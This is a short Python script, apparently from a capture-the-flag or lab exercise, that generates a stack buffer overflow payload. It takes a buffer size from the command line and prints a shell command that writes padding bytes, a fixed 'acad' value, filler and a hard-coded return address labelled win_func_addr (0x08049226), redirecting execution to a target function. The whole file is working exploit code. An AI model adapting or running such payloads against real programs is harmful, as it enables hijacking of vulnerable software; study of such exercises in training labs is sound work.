import sys

if(len(sys.argv)!=2):
    print("buffer size missing!!!")
    exit(1)

buffer_size=int(sys.argv[1])

win_func_addr=(0x08049226).to_bytes(4,'little')

payload_cmd="$(python -c \"import sys;sys.stdout.buffer.write("
payload_size=buffer_size+4+16+4

payload_cmd+=rf"b'{payload_size}\n'+b'A'*{buffer_size}+b'acad'+b'C'*16+"
payload_cmd+=rf"{win_func_addr}+b'\n')"
payload_cmd+="\")"

print(payload_cmd)
